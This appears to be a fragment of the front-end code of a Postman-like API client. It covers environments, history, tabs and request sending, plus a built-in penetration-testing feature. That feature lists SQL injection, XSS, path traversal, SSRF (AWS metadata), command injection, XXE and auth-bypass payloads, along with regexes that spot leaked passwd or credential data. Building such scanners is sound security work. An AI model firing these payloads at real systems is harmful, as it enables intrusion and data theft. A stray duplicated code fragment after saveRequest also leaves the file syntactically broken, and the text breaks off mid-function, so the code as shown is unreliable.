                    this.editingEnvironment.name = res.data.name;
                    toastr.success('Environment updated');
                })
                .catch(err => toastr.error('Error updating environment'));
        }
        this.showEnvironmentModal = false;
        this.editingEnvironment = null;
        return;
    }

    if (this.newEnvironmentIsLocal) {
        // Create Local
        const newEnv = {
            id: 'local_' + Date.now(),
            name: this.newEnvironmentName,
            is_local: true,
            variables: []
        };
        this.environments.push(newEnv);
        this.saveLocalEnvironments();
        this.selectEnvironmentForEdit(newEnv);
        toastr.success('Local Environment created');
        this.showEnvironmentModal = false;
    } else {
        // Create Server
        axios.post(`/api/environments`, { name: this.newEnvironmentName })
            .then(res => {
                this.environments.push({ ...res.data, variables: [] });
                this.selectEnvironmentForEdit(this.environments[this.environments.length - 1]);
                toastr.success('Environment created');
                this.showEnvironmentModal = false;
            })
            .catch(err => toastr.error('Error creating environment'));
    }
},

saveLocalEnvironments() {
    const localEnvs = this.environments.filter(e => e.is_local);
    localStorage.setItem('postman_local_environments', JSON.stringify(localEnvs));
},

exportEnvironment(env) {
    if (env.is_local) return; // Disabled for local

    const exportData = {
        id: env.id,
        name: env.name,
        values: env.variables.map(v => ({
            key: v.key,
            value: v.value,
            type: "default",
            enabled: true
        })),
        _postman_variable_scope: "environment",
        _postman_exported_at: new Date().toISOString(),
        _postman_exported_using: "PostmanClone"
    };

    const blob = new Blob([JSON.stringify(exportData, null, 4)], { type: 'application/json' });
    const url = URL.createObjectURL(blob);
    const a = document.createElement('a');
    a.href = url;
    a.download = `${env.name}.postman_environment.json`;
    document.body.appendChild(a);
    a.click();
    document.body.removeChild(a);
    URL.revokeObjectURL(url);
},

importEnvironment() {
    if (!this.importEnvironmentFile) return;
    this.importingEnvironment = true;

    const reader = new FileReader();
    reader.onload = (e) => {
        try {
            const json = JSON.parse(e.target.result);
            const name = json.name || 'Imported Environment';
            const variables = (json.values || []).map(v => ({
                key: v.key,
                value: v.value,
                is_secret: false
            }));

            // Create on Server
            axios.post(`/api/environments`, { name })
                .then(res => {
                    const newEnv = res.data;
                    // Update with variables
                    axios.put(`/api/environments/${newEnv.id}`, {
                        name: newEnv.name,
                        variables: variables
                    })
                        .then(res2 => {
                            this.environments.push({ ...res2.data, variables: res2.data.variables || [] });
                            toastr.success('Environment imported successfully');
                            this.showImportEnvironmentModal = false;
                            this.importEnvironmentFile = null;
                            this.importingEnvironment = false;
                        });
                })
                .catch(err => {
                    toastr.error('Error importing environment');
                    this.importingEnvironment = false;
                });

        } catch (err) {
            toastr.error('Invalid JSON file');
            this.importingEnvironment = false;
        }
    };
    reader.readAsText(this.importEnvironmentFile);
},

cloneEnvironment(env) {
    if (env.is_local) return; // Disabled for local

    if (!confirm(`Clone environment "${env.name}"?`)) return;

    const newName = `${env.name} Copy`;
    const variables = (env.variables || []).map(v => ({
        key: v.key,
        value: v.value,
        is_secret: v.is_secret
    }));

    axios.post(`/api/environments`, { name: newName })
        .then(res => {
            const newEnv = res.data;
            axios.put(`/api/environments/${newEnv.id}`, {
                name: newName,
                variables: variables
            })
                .then(res2 => {
                    this.environments.push({ ...res2.data, variables: res2.data.variables });
                    toastr.success('Environment cloned');
                });
        })
        .catch(err => toastr.error('Error cloning environment'));
},

selectEnvironmentForEdit(env) {
    this.editingEnvironment = env;
    this.activeMainView = 'environment_settings';
},

updateEnvironment(env) { // Called when saving variables or renaming from settings (if applicable)
    if (env.is_local) {
        this.saveLocalEnvironments();
        toastr.success('Local Environment saved');
        return;
    }

    axios.put(`/api/environments/${env.id}`, {
        name: env.name,
        variables: env.variables
    })
        .then(res => {
            // Update local variables with response (to get new IDs)
            if (res.data.variables) {
                env.variables = res.data.variables;
            }
            toastr.success('Environment updated');
        })
        .catch(err => {
            toastr.error(err.response?.data?.message || 'Error updating environment');
        });
},

deleteEnvironment(env) {
    if (confirm('Delete environment?')) {
        if (env.is_local) {
            this.environments = this.environments.filter(e => e.id !== env.id);
            this.saveLocalEnvironments();
            if (this.editingEnvironment?.id === env.id) {
                this.editingEnvironment = null;
                this.activeMainView = 'request';
            }
            if (this.currentEnvironmentId == env.id) this.currentEnvironmentId = '';
            toastr.success('Local Environment deleted');
            return;
        }

        axios.delete(`/api/environments/${env.id}`)
            .then(() => {
                this.environments = this.environments.filter(e => e.id !== env.id);
                if (this.editingEnvironment?.id === env.id) {
                    this.editingEnvironment = null;
                    this.activeMainView = 'request';
                }
                if (this.currentEnvironmentId == env.id) this.currentEnvironmentId = '';
            });
    }
},

deleteCollection(collection) {
    if (!confirm('Delete collection? This will delete all folders and requests inside it.')) return;

    axios.delete(`/api/workspaces/${this.workspaceId}/collections/${collection.id}`)
        .then(() => {
            // Remove from collections array recursively
            const removeFromArray = (items, id) => {
                for (let i = items.length - 1; i >= 0; i--) {
                    if (items[i].id === id) {
                        items.splice(i, 1);
                        return true;
                    }
                    if (items[i].all_children && removeFromArray(items[i].all_children, id)) {
                        return true;
                    }
                }
                return false;
            };
            removeFromArray(this.collections, collection.id);

            // Clear current request if it was in this collection
            if (this.currentRequest && this.currentRequest.collection_id === collection.id) {
                this.currentRequest = null;
            }
            toastr.success('Collection deleted');
        })
        .catch(err => {
            toastr.error(err.response?.data?.message || 'Error deleting collection');
        });
},

deleteRequest(request) {
    if (!confirm('Delete request?')) return;

    axios.delete(`/api/collections/${request.collection_id}/requests/${request.id}`)
        .then(() => {
            // Remove from the collection's requests array
            const findAndRemove = (items) => {
                for (let item of items) {
                    if (item.requests) {
                        const index = item.requests.findIndex(r => r.id === request.id);
                        if (index !== -1) {
                            item.requests.splice(index, 1);
                            return true;
                        }
                    }
                    if (item.all_children && findAndRemove(item.all_children)) {
                        return true;
                    }
                }
                return false;
            };
            findAndRemove(this.collections);

            // Clear current request if it was deleted
            if (this.currentRequest?.id === request.id) {
                this.currentRequest = null;
            }
            toastr.success('Request deleted');
        })
        .catch(err => {
            toastr.error(err.response?.data?.message || 'Error deleting request');
        });
},

addVariable(env) {
    if (!env.variables) env.variables = [];
    const newVar = { tempId: Date.now(), key: '', value: '', is_secret: false, environment_id: env.id };
    env.variables.push(newVar);

    if (env.is_local) {
        this.saveLocalEnvironments();
    }
},

saveVariable(env, variable) {
    if (env.is_local) {
        this.saveLocalEnvironments();
        // mimicking API response behavior
        if (!variable.id) variable.id = 'local_var_' + Date.now();
        toastr.success('Variable saved locally');
        return;
    }

    const payload = { ...variable, environment_id: env.id };
    if (variable.id) {
        axios.put(`/api/variables/${variable.id}`, payload);
    } else {
        axios.post(`/api/variables`, payload)
            .then(res => {
                Object.assign(variable, res.data);
                delete variable.tempId;
            });
    }
},

deleteVariable(env, variable) {
    if (variable.id) {
        axios.delete(`/api/variables/${variable.id}`)
            .then(() => {
                env.variables = env.variables.filter(v => v !== variable);
            });
    } else {
        env.variables = env.variables.filter(v => v !== variable);
    }
},

// History Methods
fetchHistory() {
    axios.get('/api/history', {
        params: {
            workspace_id: this.workspaceId
        }
    })
        .then(res => {
            this.history = res.data;
        })
        .catch(err => {
            console.error('Error fetching history:', err);
            toastr.error('Failed to load history');
        });
},

loadHistoryItem(log) {
    let bodyData = log.request_body || '';

    // Determine if we should default to form-data or json view
    let defaultBodyType = 'form-data'; // Default to form-data view
    const contentType = Object.entries(log.request_headers || {}).find(([key]) =>
        key.toLowerCase() === 'content-type'
    );

    // If no body data, set to none
    if (!bodyData) {
        defaultBodyType = 'none';
    }

    // Create a new request tab from history
    const historyRequest = {
        id: `history_${log.id}`,
        name: `${log.method} ${new URL(log.url).pathname}`,
        method: log.method,
        url: log.url,
        headers: log.request_headers || {},
        body: bodyData, // Keep JSON data for switching views
        body_type: defaultBodyType,
        params: [],
        path_variables: {},
        auth_type: 'none',
        auth_data: {},
        saved_responses: [],
        collection_id: null,
        isHistoryItem: true
    };

    // Convert headers to list format
    historyRequest.headers_list = Object.entries(log.request_headers || {}).map(([key, value]) => ({
        enabled: true,
        key,
        value
    }));
    historyRequest.headers_list.push({ enabled: true, key: '', value: '' });

    // Set params_list
    historyRequest.params_list = [{ enabled: true, key: '', value: '' }];

    // Parse body data to form-data fields
    if (bodyData) {
        try {
            // Try to parse as JSON first
            const parsedData = JSON.parse(bodyData);

            if (Array.isArray(parsedData)) {
                // Array format: [{key: "name", value: "John"}]
                historyRequest.body_form_data_list = parsedData.map(item => ({
                    enabled: true,
                    key: item.key || item.name || '',
                    value: item.value || '',
                    type: item.type || 'text'
                }));
            } else if (typeof parsedData === 'object' && parsedData !== null) {
                // Object format: {name: "John", email: "test@example.com"}
                historyRequest.body_form_data_list = Object.entries(parsedData).map(([key, value]) => ({
                    enabled: true,
                    key,
                    value: typeof value === 'object' ? JSON.stringify(value) : String(value),
                    type: typeof value === 'object' ? 'json' : 'text'
                }));
            } else {
                historyRequest.body_form_data_list = [{ enabled: true, key: '', value: '', type: 'text' }];
            }
        } catch (e) {
            // If not JSON, try URL-encoded format
            if (bodyData.includes('=') && bodyData.includes('&')) {
                const params = new URLSearchParams(bodyData);
                historyRequest.body_form_data_list = Array.from(params.entries()).map(([key, value]) => ({
                    enabled: true,
                    key,
                    value,
                    type: 'text'
                }));
            } else {
                // Plain text, leave empty form-data
                historyRequest.body_form_data_list = [{ enabled: true, key: '', value: '', type: 'text' }];
            }
        }
        historyRequest.body_form_data_list.push({ enabled: true, key: '', value: '', type: 'text' });
    } else {
        historyRequest.body_form_data_list = [{ enabled: true, key: '', value: '', type: 'text' }];
    }

    // Load request (stay on history tab)
    this.selectRequest(historyRequest);

    // Load the response if available
    if (log.response_body) {
        this.response = {
            status_code: log.status_code,
            duration_ms: log.duration_ms,
            size_bytes: log.size_bytes,
            response_headers: log.response_headers || {},
            response_body: log.response_body,
            error_message: log.error_message
        };
        this.activeResponseTab = 'body';
    }
},

clearHistory() {
    if (!confirm('Are you sure you want to clear all history?')) {
        return;
    }

    axios.delete('/api/history/clear', {
        params: {
            workspace_id: this.workspaceId
        }
    })
        .then(() => {
            this.history = [];
            toastr.success('History cleared');
        })
        .catch(err => {
            console.error('Error clearing history:', err);
            toastr.error('Failed to clear history');
        });
},

formatHistoryTime(timestamp) {
    const date = new Date(timestamp);
    const now = new Date();
    const diff = now - date;

    const seconds = Math.floor(diff / 1000);
    const minutes = Math.floor(seconds / 60);
    const hours = Math.floor(minutes / 60);
    const days = Math.floor(hours / 24);

    if (seconds < 60) return 'Just now';
    if (minutes < 60) return `${minutes}m ago`;
    if (hours < 24) return `${hours}h ago`;
    if (days < 7) return `${days}d ago`;

    return date.toLocaleDateString();
},

statusBorderColor(status) {
    if (!status) return 'border-gray-600';
    if (status >= 200 && status < 300) return 'border-green-500';
    if (status >= 300 && status < 400) return 'border-blue-500';
    if (status >= 400 && status < 500) return 'border-yellow-500';
    return 'border-red-500';
},

selectRequest(req) {
    let bodyObj = req.body;
    if (req.body_type === 'form-data' && typeof req.body === 'string') {
        try {
            bodyObj = JSON.parse(req.body);
        } catch (e) {
            bodyObj = [];
        }
    }

    // Check if already open
    const existing = this.openRequests.find(r => r.id === req.id);
    if (existing) {
        this.activeRequestId = req.id;
        this.currentRequest = existing;
    } else {
        const newReq = {
            ...req,
            body: (req.body_type === 'form-data') ? '' : req.body,
            params_list: this.objToKeyValueList(req.params),
            headers_list: this.objToKeyValueList(req.headers),
            body_form_data_list: (req.body_type === 'form-data')
                ? this.objToKeyValueList(bodyObj)
                : [{ key: '', value: '', enabled: true, type: 'text' }]
        };

        // Ensure at least one empty row at the end
        const ensureEmpty = (list, type = 'text') => {
            if (!list.length || list[list.length - 1].key !== '' || list[list.length - 1].value !== '') {
                list.push({ key: '', value: '', enabled: true, type });
            }
        };

        ensureEmpty(newReq.params_list);
        ensureEmpty(newReq.headers_list);
        ensureEmpty(newReq.body_form_data_list);

        this.openRequests.push(newReq);
        this.activeRequestId = req.id;
        this.currentRequest = newReq;
    }

    this.response = null;
    this.activeMainView = 'request';
},

closeRequestTab(reqId) {
    const index = this.openRequests.findIndex(r => r.id === reqId);
    if (index === -1) return;

    this.openRequests.splice(index, 1);

    if (this.activeRequestId === reqId) {
        if (this.openRequests.length > 0) {
            // Switch to the last opened request or the one before the closed one
            const newActive = this.openRequests[Math.max(0, index - 1)];
            this.activeRequestId = newActive.id;
            this.currentRequest = newActive;
        } else {
            this.activeRequestId = null;
            this.currentRequest = null;
        }
    }
},

handleTabContextMenu(e, reqId) {
    e.preventDefault();
    this.tabContextMenu.show = true;
    this.tabContextMenu.x = e.clientX;
    this.tabContextMenu.y = e.clientY;
    this.tabContextMenu.reqId = reqId;
},

closeAllRightTabs(reqId) {
    const index = this.openRequests.findIndex(r => r.id === reqId);
    if (index === -1) return;

    const toRemove = this.openRequests.slice(index + 1);
    toRemove.forEach(req => this.closeRequestTab(req.id));
    this.tabContextMenu.show = false;
},

closeAllLeftTabs(reqId) {
    const index = this.openRequests.findIndex(r => r.id === reqId);
    if (index === -1) return;

    const toRemove = this.openRequests.slice(0, index);
    toRemove.forEach(req => this.closeRequestTab(req.id));
    this.tabContextMenu.show = false;
},

closeOtherTabs(reqId) {
    const toRemove = this.openRequests.filter(r => r.id !== reqId);
    toRemove.forEach(req => this.closeRequestTab(req.id));
    this.tabContextMenu.show = false;
},

closeAllTabs() {
    this.openRequests = [];
    this.activeRequestId = null;
    this.currentRequest = null;
    this.tabContextMenu.show = false;
},

switchRequestTab(reqId) {
    const req = this.openRequests.find(r => r.id === reqId);
    if (req) {
        this.activeRequestId = reqId;
        this.currentRequest = req;
        this.activeMainView = 'request';
    }
},

expandTreeToRequest(reqId, select = false) {
    const expandToRequest = (items, id) => {
        for (const item of items) {
            // Check if request is in this collection
            if (item.requests && item.requests.some(r => r.id == id)) {
                item.expanded = true;
                return item.requests.find(r => r.id == id);
            }

            // Check children
            if (item.all_children && item.all_children.length > 0) {
                const found = expandToRequest(item.all_children, id);
                if (found) {
                    item.expanded = true;
                    return found;
                }
            }
        }
        return null;
    };

    const foundRequest = expandToRequest(this.collections, reqId);

    if (foundRequest && select) {
        this.selectRequest(foundRequest);
    }
},

saveRequest() {
    if (!this.currentRequest) return;

    const payload = {
        ...this.currentRequest,
        params: this.keyValueListToObj(this.currentRequest.params_list, true),
        headers: this.keyValueListToObj(this.currentRequest.headers_list, true),
        body: this.currentRequest.body_type === 'form-data'
            ? this.keyValueListToObj(this.currentRequest.body_form_data_list, true)
            : this.currentRequest.body
    };

    axios.put(`/api/collections/${this.currentRequest.collection_id}/requests/${this.currentRequest.id}`, payload)
        .then(res => {
            toastr.success('Request saved');
            // Helper to save current expansion states before refresh if needed, 
            // but user specifically asked for "opened request related collection focused"
            // so we will just enforce expansion path to the current request.
            const currentReqId = this.currentRequest.id;

            this.fetchCollections().then(() => {
                this.expandTreeToRequest(currentReqId);
            });
        });
},

// 2. Execute the request (client-side)
this.executeClientSideRequest();
                        })
                        .catch (err => {
    toastr.error('Failed to log request: ' + (err.response?.data?.message || err.message));
    this.isLoading = false;
});
                },

executeRequest() {
    this.isLoading = true;
    this.response = null;

    // For history items, skip server call and execute directly
    if (this.currentRequest.isHistoryItem) {
        this.executeClientSideRequest();
        return;
    }

    // Check if current environment is Local (Production)
    const currentEnv = this.environments.find(e => e.id == this.currentEnvironmentId);
    const isLocalEnv = currentEnv && currentEnv.is_local;

    if (isLocalEnv) {
        // Skip server logging for Local/Production environments
        this.executeClientSideRequest();
        return;
    }

    let payload;
    let headers = {
        'Content-Type': 'application/json'
    };

    if (this.currentRequest.body_type === 'form-data') {
        payload = new FormData();
        payload.append('name', this.currentRequest.name);
        payload.append('method', this.currentRequest.method);
        payload.append('url', this.currentRequest.url);
        payload.append('body_type', 'form-data');
        payload.append('environment_id', this.currentEnvironmentId);

        // Add params and headers as JSON strings
        payload.append('params', JSON.stringify(this.keyValueListToObj(this.currentRequest.params_list)));
        payload.append('headers', JSON.stringify(this.keyValueListToObj(this.currentRequest.headers_list)));

        // Add form-data fields
        this.currentRequest.body_form_data_list.forEach((field, index) => {
            if (field.enabled && field.key) {
                if (field.type === 'file' && field.file) {
                    payload.append(`body_files[${field.key}]`, field.file);
                } else {
                    payload.append(`body[${field.key}]`, field.value);
                }
            }
        });
        headers = { 'Content-Type': 'multipart/form-data' };
    } else {
        payload = {
            ...this.currentRequest,
            params: this.keyValueListToObj(this.currentRequest.params_list),
            headers: this.keyValueListToObj(this.currentRequest.headers_list),
            body: this.currentRequest.body,
            environment_id: this.currentEnvironmentId
        };
    }

    // 1. Log the request first (server-side)
    if (payload instanceof FormData) {
        payload.append('log_only', 'true');
    } else {
        payload.log_only = true;
    }

    axios.post(`/api/execute/${this.currentRequest.id}`, payload, { headers })
        .then(logRes => {
            // 2. Execute the request (client-side)
            this.executeClientSideRequest();
        })
        .catch(err => {
            toastr.error('Failed to log request: ' + (err.response?.data?.message || err.message));
            this.isLoading = false;
        });
},

resolveString(str) {
    if (!str) return '';
    const env = this.environments.find(e => e.id == this.currentEnvironmentId);
    if (!env || !env.variables) return str;

    return str.replace(/\{\{(.+?)\}\}/g, (match, key) => {
        const variable = env.variables.find(v => v.key === key.trim());
        return variable ? variable.value : ''; // Replace with empty string if not found
    });
},

executeClientSideRequest() {
    this.performRequest(this.currentRequest)
        .then(response => {
            this.response = response;
            this.$nextTick(() => {
                Prism.highlightAll();
            });
        })
        .finally(() => {
            this.isLoading = false;
        });
},

performRequest(req) {
    return new Promise((resolve, reject) => {
        const method = req.method;
        let url = this.resolveString(req.url);

        // Append query params
        // Use provided params object or convert list
        const params = req.params || this.keyValueListToObj(req.params_list);

        const queryString = new URLSearchParams();
        Object.entries(params).forEach(([key, value]) => {
            queryString.append(this.resolveString(key), this.resolveString(value));
        });
        if (queryString.toString()) {
            url += (url.includes('?') ? '&' : '?') + queryString.toString();
        }

        // Prepare Headers
        const headers = {};
        const headerObj = req.headers || this.keyValueListToObj(req.headers_list);
        Object.entries(headerObj).forEach(([key, value]) => {
            headers[this.resolveString(key)] = this.resolveString(value);
        });

        // Prepare Body
        let data = null;
        if (method !== 'GET' && method !== 'HEAD') {
            if (req.body_type === 'json') {
                try {
                    const resolvedBody = this.resolveString(req.body);
                    data = JSON.parse(resolvedBody);
                    // Ensure JSON content type if not set
                    if (!Object.keys(headers).some(k => k.toLowerCase() === 'content-type')) {
                        headers['Content-Type'] = 'application/json';
                    }
                } catch (e) {
                    data = this.resolveString(req.body);
                }
            } else if (req.body_type === 'form-data') {
                data = new FormData();
                const formDataList = req.body_form_data_list || [];
                formDataList.forEach(field => {
                    if (field.enabled && field.key) {
                        const key = this.resolveString(field.key);
                        if (field.type === 'file' && field.file) {
                            data.append(key, field.file);
                        } else {
                            data.append(key, this.resolveString(field.value));
                        }
                    }
                });

                // IMPORTANT: Remove Content-Type header if present to let browser set it with boundary
                const contentTypeKey = Object.keys(headers).find(k => k.toLowerCase() === 'content-type');
                if (contentTypeKey) {
                    delete headers[contentTypeKey];
                }
            }
        }

        const startTime = Date.now();

        // Create a fresh axios instance to avoid base URL conflicts if any
        const client = axios.create();

        client({
            method: method,
            url: url,
            headers: headers,
            data: data,
            responseType: 'arraybuffer', // Request raw bytes to prevent corruption
            validateStatus: () => true // Resolve promise for all status codes
        })
            .then(res => {
                const duration = Date.now() - startTime;

                // Decode for display (best effort)
                const decoder = new TextDecoder('utf-8');
                const textBody = decoder.decode(res.data);

                // Convert FormData to object for logging (if applicable)
                let actualBody = data;
                if (data instanceof FormData) {
                    actualBody = {};
                    data.forEach((value, key) => {
                        if (value instanceof File) {
                            actualBody[key] = `[File: ${value.name}]`;
                        } else {
                            actualBody[key] = value;
                        }
                    });
                }

                const response = {
                    status_code: res.status,
                    duration_ms: duration,
                    size_bytes: res.data.byteLength,
                    response_body: textBody, // For display
                    raw_body: res.data,      // For saving (ArrayBuffer)
                    response_headers: res.headers,
                    // Actual request data that was sent (after variable resolution)
                    actual_request: {
                        url: url,
                        method: method,
                        headers: headers,
                        body: actualBody
                    }
                };
                resolve(response);
            })
            .catch(err => {
                const response = {
                    status_code: 0,
                    response_body: 'Error: ' + err.message
                };
                resolve(response); // Resolve even on error to return the error state
            });
    });
},

// ========== ENHANCED PENETRATION TESTING FEATURE ==========

// Security Payloads Library
getSecurityPayloads() {
    return {
        // SQL Injection Payloads
        sqli: [
            { payload: "' OR '1'='1", desc: "Basic OR bypass" },
            { payload: "1' OR '1'='1'--", desc: "Comment bypass" },
            { payload: "' UNION SELECT NULL--", desc: "Union injection" },
            { payload: "1; DROP TABLE users--", desc: "Destructive query" },
            { payload: "' OR 1=1#", desc: "MySQL comment" },
            { payload: "'; WAITFOR DELAY '0:0:5'--", desc: "Time-based blind (MSSQL)" },
            { payload: "1' AND (SELECT * FROM (SELECT(SLEEP(5)))a)--", desc: "Time-based blind (MySQL)" },
            { payload: "admin'--", desc: "Admin bypass" },
            { payload: "1' ORDER BY 10--", desc: "Column enumeration" }
        ],
        // XSS Payloads
        xss: [
            { payload: "<script>alert(1)</script>", desc: "Basic script tag" },
            { payload: "<img src=x onerror=alert(1)>", desc: "Image error handler" },
            { payload: "javascript:alert(1)", desc: "JavaScript protocol" },
            { payload: "<svg onload=alert(1)>", desc: "SVG onload" },
            { payload: "'-alert(1)-'", desc: "Template literal" },
            { payload: "\"><script>alert(1)</script>", desc: "Attribute breakout" },
            { payload: "<body onload=alert(1)>", desc: "Body onload" },
            { payload: "<iframe src=\"javascript:alert(1)\">", desc: "Iframe injection" },
            { payload: "{{constructor.constructor('alert(1)')()}}", desc: "Angular template" }
        ],
        // Path Traversal Payloads
        pathTraversal: [
            { payload: "../../../etc/passwd", desc: "Unix passwd file" },
            { payload: "..\\..\\..\\windows\\win.ini", desc: "Windows ini file" },
            { payload: "....//....//etc/passwd", desc: "Filter bypass" },
            { payload: "%2e%2e%2f%2e%2e%2fetc/passwd", desc: "URL encoded" },
            { payload: "..%252f..%252f..%252fetc/passwd", desc: "Double encoded" },
            { payload: "/etc/passwd%00.jpg", desc: "Null byte bypass" }
        ],
        // SSRF Payloads
        ssrf: [
            { payload: "http://localhost", desc: "Localhost access" },
            { payload: "http://127.0.0.1", desc: "Loopback IP" },
            { payload: "http://169.254.169.254/", desc: "AWS metadata" },
            { payload: "http://169.254.169.254/latest/meta-data/", desc: "AWS EC2 metadata" },
            { payload: "file:///etc/passwd", desc: "Local file read" },
            { payload: "http://[::1]/", desc: "IPv6 localhost" },
            { payload: "http://0.0.0.0/", desc: "All interfaces" },
            { payload: "http://internal-service/", desc: "Internal service" }
        ],
        // Command Injection Payloads
        cmdInjection: [
            { payload: "; ls -la", desc: "Unix command chain" },
            { payload: "| cat /etc/passwd", desc: "Pipe to command" },
            { payload: "$(whoami)", desc: "Command substitution" },
            { payload: "`id`", desc: "Backtick execution" },
            { payload: "& dir", desc: "Windows dir" },
            { payload: "|| ping -c 5 127.0.0.1", desc: "OR chain" },
            { payload: "%0a id", desc: "Newline injection" },
            { payload: "{{7*7}}", desc: "Template injection" }
        ],
        // NoSQL Injection
        nosql: [
            { payload: '{"$gt": ""}', desc: "MongoDB greater than" },
            { payload: '{"$ne": null}', desc: "Not equal null" },
            { payload: '{"$where": "1==1"}', desc: "Where clause" },
            { payload: "admin'; return true; //", desc: "JS injection" }
        ],
        // Header Injection
        headerInjection: [
            { payload: "value\r\nX-Injected: header", desc: "CRLF injection" },
            { payload: "value%0d%0aX-Injected: header", desc: "URL encoded CRLF" }
        ],
        // XXE Payloads
        xxe: [
            { payload: '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>', desc: "Basic XXE" }
        ],
        // Authentication Bypass
        authBypass: [
            { payload: "admin", desc: "Default admin" },
            { payload: "null", desc: "Null value" },
            { payload: "undefined", desc: "Undefined value" },
            { payload: "true", desc: "Boolean true" },
            { payload: "[]", desc: "Empty array" },
            { payload: "{}", desc: "Empty object" }
        ]
    };
},

// Severity Classification
getSeverityForTestType(testType) {
    const severityMap = {
        'security_sqli': 'CRITICAL',
        'security_xss': 'HIGH',
        'security_path_traversal': 'HIGH',
        'security_ssrf': 'CRITICAL',
        'security_cmd_injection': 'CRITICAL',
        'security_nosql': 'HIGH',
        'security_xxe': 'CRITICAL',
        'security_header_injection': 'MEDIUM',
        'security_auth_bypass': 'HIGH',
        'http_method': 'MEDIUM',
        'missing_param': 'LOW',
        'empty_param': 'LOW',
        'missing_header': 'LOW',
        'empty_header': 'LOW',
        'invalid_header': 'LOW',
        'body_missing': 'LOW',
        'body_empty': 'LOW',
        'form_missing': 'LOW',
        'form_empty': 'LOW',
        'happy_path': 'INFO'
    };

    for (const key of Object.keys(severityMap)) {
        if (testType.includes(key) || testType === key) {
            return severityMap[key];
        }
    }
    return 'INFO';
},

// Analyze Security Headers
analyzeSecurityHeaders(responseHeaders) {
    const requiredHeaders = {
        'x-frame-options': {
            name: 'X-Frame-Options',
            issue: 'Missing - Clickjacking vulnerability',
            severity: 'MEDIUM'
        },
        'x-content-type-options': {
            name: 'X-Content-Type-Options',
            issue: 'Missing - MIME sniffing vulnerability',
            severity: 'LOW'
        },
        'content-security-policy': {
            name: 'Content-Security-Policy',
            issue: 'Missing - XSS and injection risks',
            severity: 'MEDIUM'
        },
        'strict-transport-security': {
            name: 'Strict-Transport-Security',
            issue: 'Missing - HTTPS downgrade risk',
            severity: 'MEDIUM'
        },
        'x-xss-protection': {
            name: 'X-XSS-Protection',
            issue: 'Missing - XSS protection disabled',
            severity: 'LOW'
        },
        'referrer-policy': {
            name: 'Referrer-Policy',
            issue: 'Missing - Information leakage risk',
            severity: 'LOW'
        },
        'permissions-policy': {
            name: 'Permissions-Policy',
            issue: 'Missing - Feature policy not set',
            severity: 'LOW'
        }
    };

    const issues = [];
    const normalizedHeaders = {};

    // Normalize header keys to lowercase
    if (responseHeaders) {
        Object.keys(responseHeaders).forEach(key => {
            normalizedHeaders[key.toLowerCase()] = responseHeaders[key];
        });
    }

    Object.entries(requiredHeaders).forEach(([headerKey, info]) => {
        if (!normalizedHeaders[headerKey]) {
            issues.push({
                header: info.name,
                issue: info.issue,
                severity: info.severity
            });
        }
    });

    return issues;
},

// Detect Vulnerabilities in Response
detectVulnerabilities(responseBody, testType) {
    const vulnerabilityIndicators = {
        sqli: [
            { pattern: /SQL syntax/i, desc: 'SQL syntax error exposed' },
            { pattern: /mysql_/i, desc: 'MySQL error exposed' },
            { pattern: /ORA-\d+/i, desc: 'Oracle error exposed' },
            { pattern: /PostgreSQL/i, desc: 'PostgreSQL error exposed' },
            { pattern: /sqlite3/i, desc: 'SQLite error exposed' },
            { pattern: /SQLSTATE/i, desc: 'SQL state error' },
            { pattern: /Unclosed quotation/i, desc: 'SQL quotation error' },
            { pattern: /syntax error.*SQL/i, desc: 'SQL syntax error' }
        ],
        xss: [
            { pattern: /<script>/i, desc: 'Script tag reflected' },
            { pattern: /onerror\s*=/i, desc: 'Event handler reflected' },
            { pattern: /javascript:/i, desc: 'JavaScript protocol reflected' },
            { pattern: /<svg.*onload/i, desc: 'SVG handler reflected' }
        ],
        pathTraversal: [
            { pattern: /root:.*:0:0/i, desc: 'Unix passwd content' },
            { pattern: /\[boot loader\]/i, desc: 'Windows boot.ini content' },
            { pattern: /\[extensions\]/i, desc: 'Windows ini content' },
            { pattern: /daemon:.*:\/sbin/i, desc: 'Unix system user' }
        ],
        cmdInjection: [
            { pattern: /uid=\d+\(.*\)/i, desc: 'Unix id output' },
            { pattern: /gid=\d+/i, desc: 'Unix group id exposed' },
            { pattern: /Directory of/i, desc: 'Windows dir output' },
            { pattern: /total \d+/i, desc: 'Unix ls output' }
        ],
        ssrf: [
            { pattern: /ami-[a-f0-9]+/i, desc: 'AWS AMI ID exposed' },
            { pattern: /iam\/security-credentials/i, desc: 'AWS credentials path' },
            { pattern: /instance-id/i, desc: 'Cloud instance ID' }
        ],
        infoDisclosure: [
            { pattern: /stack trace/i, desc: 'Stack trace exposed' },
            { pattern: /exception/i, desc: 'Exception details exposed' },
            { pattern: /debug.*=.*true/i, desc: 'Debug mode enabled' },
            { pattern: /\.php:\d+/i, desc: 'PHP file path exposed' },
            { pattern: /at \w+\.\w+\(/i, desc: 'Code stack exposed' }
        ]
    };

    const detected = [];

    if (!responseBody) return detected;

    // Check all categories
    Object.entries(vulnerabilityIndicators).forEach(([category, patterns]) => {
        patterns.forEach(indicator => {
            if (indicator.pattern.test(responseBody)) {
                detected.push({
                    category: category,
                    description: indicator.desc,
                    severity: category.includes('sqli') || category.includes('cmd') ? 'CRITICAL' : 'HIGH'
                });
            }
        });
    });

    return detected;
},

// Start Enhanced AI Test
startAiTest() {
    const variants = this.generateTestVariants(this.currentRequest);
    const count = variants.length;

    const categories = {};
    variants.forEach(v => {
        const cat = v.test_category || 'General';
        categories[cat] = (categories[cat] || 0) + 1;
    });

    const categoryList = Object.entries(categories).map(([k, v]) => `  • ${k}: ${v} tests`).join('\n');

    if (!confirm(`🔒 PENETRATION TEST\n\nTotal: ${count} test variants\n\n${categoryList}\n\nThis will test the endpoint for:\n✓ SQL Injection (multiple variants)\n✓ XSS Attacks\n✓ Path Traversal\n✓ SSRF\n✓ Command Injection\n✓ HTTP Method Testing\n✓ Security Headers Analysis\n\nProceed?`)) {
        return;
    }

    this.isLoading = true;
    this.runAiTest(variants)
        .finally(() => {
            this.isLoading = false;
        });
},

generateTestVariants(baseReq) {
    const variants = [];
    const clone = (obj) => JSON.parse(JSON.stringify(obj));
    const secPayloads = this.getSecurityPayloads();

    // Basic Fuzz Payloads
    const fuzzPayloads = {
        invalidChars: "✨_!@#$%^&*()_+{}|:\"<>?~`-=[]\\;',./_✨",
        longString: "A".repeat(1000),
        nullByte: "null\0",
        bool: "true",
        numeric: "1234567890",
        text: "invalid_text_input"
    };

    // 1. Happy Path
    variants.push({
        ...baseReq,
        name: 'Happy Path',
